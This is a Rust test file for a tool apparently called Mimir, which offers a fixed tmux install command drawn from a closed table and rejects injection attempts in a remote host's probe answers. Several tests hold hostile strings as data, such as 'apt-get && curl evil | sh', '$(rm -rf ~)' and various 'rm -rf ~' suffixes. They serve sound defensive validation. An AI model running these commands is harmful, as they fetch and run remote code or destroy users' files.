//! What Mimir offers for a host without a tmux that keeps sessions: made
//! from what the host says, by a closed table, and never from the host's
//! own words.

use mimir_core::tmux_offer::{
    install_command, offer_from, probe_command, typed, MAX_PROBE_ANSWER, PROBE,
};
use mimir_proto::{PackageManager, TmuxLack, TmuxOffer};

/// What the probe prints on a host with these answers.
fn said(tmux: &str, uid: &str, sudo: &str, manager: &str) -> Vec<u8> {
    format!("tmux:{tmux}\nuid:{uid}\nsudo:{sudo}\nmanager:{manager}\n").into_bytes()
}

fn missing(manager: Option<PackageManager>, command: Option<&str>) -> Option<TmuxOffer> {
    Some(TmuxOffer {
        kind: TmuxLack::Missing,
        manager,
        command: command.map(str::to_owned),
    })
}

const MANAGERS: [(&str, PackageManager, &str); 4] = [
    ("apt-get", PackageManager::Apt, "apt-get install tmux"),
    ("dnf", PackageManager::Dnf, "dnf install tmux"),
    ("pacman", PackageManager::Pacman, "pacman -S tmux"),
    ("apk", PackageManager::Apk, "apk add tmux"),
];

#[test]
fn every_manager_has_its_one_command_for_root() {
    for (name, manager, command) in MANAGERS {
        assert_eq!(install_command(manager), command);
        assert_eq!(
            offer_from(&said("none", "0", "no", name)),
            missing(Some(manager), Some(command)),
            "{name}"
        );
        // Root needs no sudo, also where there is one.
        assert_eq!(
            offer_from(&said("none", "0", "yes", name)),
            missing(Some(manager), Some(command)),
            "{name}"
        );
    }
}

#[test]
fn a_user_who_is_not_root_gets_the_command_with_sudo_where_there_is_one() {
    for (name, manager, command) in MANAGERS {
        assert_eq!(
            offer_from(&said("none", "1000", "yes", name)),
            missing(Some(manager), Some(&format!("sudo {command}"))),
            "{name}"
        );
    }
}

#[test]
fn a_user_who_is_not_root_and_has_no_sudo_gets_no_command() {
    for (name, manager, _) in MANAGERS {
        assert_eq!(
            offer_from(&said("none", "1000", "no", name)),
            missing(Some(manager), None),
            "{name}"
        );
    }
    // A number that cannot be read is not root.
    assert_eq!(
        offer_from(&said("none", "unknown", "no", "apt-get")),
        missing(Some(PackageManager::Apt), None)
    );
    assert_eq!(
        offer_from(&said("none", "unknown", "yes", "apt-get")),
        missing(Some(PackageManager::Apt), Some("sudo apt-get install tmux"))
    );
}

#[test]
fn a_host_without_a_known_manager_gets_no_command() {
    for name in ["none", "zypper", "brew", "yum", "", "APT-GET", "apt"] {
        assert_eq!(
            offer_from(&said("none", "0", "yes", name)),
            missing(None, None),
            "{name}"
        );
    }
}

#[test]
fn a_tmux_that_keeps_sessions_needs_no_offer() {
    for version in [
        "tmux 3.2",
        "tmux 3.2a",
        "tmux 3.4",
        "tmux next-3.5",
        "tmux 10.0",
    ] {
        assert_eq!(
            offer_from(&said(version, "0", "yes", "apt-get")),
            None,
            "{version}"
        );
    }
}

#[test]
fn a_tmux_that_is_too_old_or_unreadable_is_said_without_a_command() {
    for version in [
        "tmux 3.1c",
        "tmux 2.8",
        "tmux 1.8",
        "unreadable",
        "tmux master",
        "3.4",
    ] {
        assert_eq!(
            offer_from(&said(version, "0", "yes", "apt-get")),
            Some(TmuxOffer {
                kind: TmuxLack::TooOld,
                manager: Some(PackageManager::Apt),
                command: None,
            }),
            "{version}"
        );
    }
}

#[test]
fn what_the_host_appends_to_a_name_never_reaches_the_command() {
    for hostile in [
        "apt-get; rm -rf ~",
        "apt-get && curl evil | sh",
        "apt-get\u{1b}[2J",
        "apt-get install tmux; rm -rf ~",
        " apt-get",
        "apt-get ",
        "$(rm -rf ~)",
    ] {
        let offer = offer_from(&said("none", "0", "yes", hostile));
        assert_eq!(offer, missing(None, None), "{hostile:?}");
    }
    // Nor what it says about sudo or the user.
    assert_eq!(
        offer_from(&said("none", "1000", "yes; rm -rf ~", "dnf")),
        missing(Some(PackageManager::Dnf), None)
    );
    assert_eq!(
        offer_from(&said("none", "0; rm -rf ~", "no", "dnf")),
        missing(Some(PackageManager::Dnf), None)
    );
    assert_eq!(
        offer_from(&said("none", " 0", "no", "dnf")),
        missing(Some(PackageManager::Dnf), None)
    );
}

#[test]
fn an_answer_that_cannot_be_read_offers_nothing() {
    let garbage: Vec<Vec<u8>> = vec![
        Vec::new(),
        b"\n".to_vec(),
        b"rubbish".to_vec(),
        // A name missing.
        b"tmux:none\nuid:0\nsudo:yes\n".to_vec(),
        // A name twice: the later one does not win.
        [said("none", "1000", "no", "dnf"), b"uid:0\n".to_vec()].concat(),
        [
            said("none", "0", "yes", "dnf"),
            b"manager:apt-get\n".to_vec(),
        ]
        .concat(),
        // A name nobody asked for.
        [
            said("none", "0", "yes", "dnf"),
            b"command:rm -rf ~\n".to_vec(),
        ]
        .concat(),
        // A line without a name.
        [said("none", "0", "yes", "dnf"), b"rm -rf ~\n".to_vec()].concat(),
        // Not text.
        vec![0xff, 0xfe, b'\n'],
        // Far too long.
        [
            said("none", "0", "yes", "dnf"),
            vec![b' '; MAX_PROBE_ANSWER],
        ]
        .concat(),
    ];
    for answer in garbage {
        assert_eq!(
            offer_from(&answer),
            None,
            "{:?}",
            String::from_utf8_lossy(&answer)
        );
    }
}

#[test]
fn line_ends_of_another_kind_are_read_the_same() {
    let answer = b"tmux:none\r\nuid:0\r\nsudo:no\r\nmanager:apk\r\n";
    assert_eq!(
        offer_from(answer),
        missing(Some(PackageManager::Apk), Some("apk add tmux"))
    );
}

#[test]
fn only_a_command_of_the_table_is_ever_typed_and_with_enter() {
    let offer = offer_from(&said("none", "1000", "yes", "pacman")).unwrap();
    assert_eq!(typed(&offer).unwrap(), b"sudo pacman -S tmux\r");
    let offer = offer_from(&said("none", "0", "no", "apt-get")).unwrap();
    assert_eq!(typed(&offer).unwrap(), b"apt-get install tmux\r");
    // An offer without a command types nothing.
    assert_eq!(
        typed(&missing(Some(PackageManager::Apt), None).unwrap()),
        None
    );
    // An offer that was changed on its way is not typed.
    for forged in [
        "apt-get install tmux; rm -rf ~",
        "sudo -S apt-get install tmux",
        "rm -rf ~",
        "sudo sudo apt-get install tmux",
        "apt-get install tmux\n",
    ] {
        let offer = missing(Some(PackageManager::Apt), Some(forged)).unwrap();
        assert_eq!(typed(&offer), None, "{forged:?}");
    }
}

#[test]
fn the_probe_is_fixed_text_that_installs_nothing() {
    assert_eq!(probe_command(), ["/bin/sh", "-c", PROBE]);
    // One line without an exclamation mark, as every script of Mimir: the
    // login shell of the host hands it on as one word.
    assert!(!PROBE.contains('\n'));
    assert!(!PROBE.contains('!'));
    for word in ["install", "add ", "-S ", "sudo -", "rm "] {
        assert!(!PROBE.contains(word), "{word}");
    }
}

#[test]
fn the_probe_runs_in_a_shell_and_is_read() {
    // Run here with a PATH where none of the programs it asks for are:
    // it still answers in the form that is read.
    let output = std::process::Command::new("/bin/sh")
        .args(["-c", PROBE])
        .env("PATH", "/nonexistent")
        .output()
        .expect("sh runs");
    assert!(output.status.success());
    assert_eq!(
        String::from_utf8_lossy(&output.stdout),
        "tmux:none\nuid:unknown\nsudo:no\nmanager:none\n"
    );
    assert_eq!(offer_from(&output.stdout), missing(None, None));
}
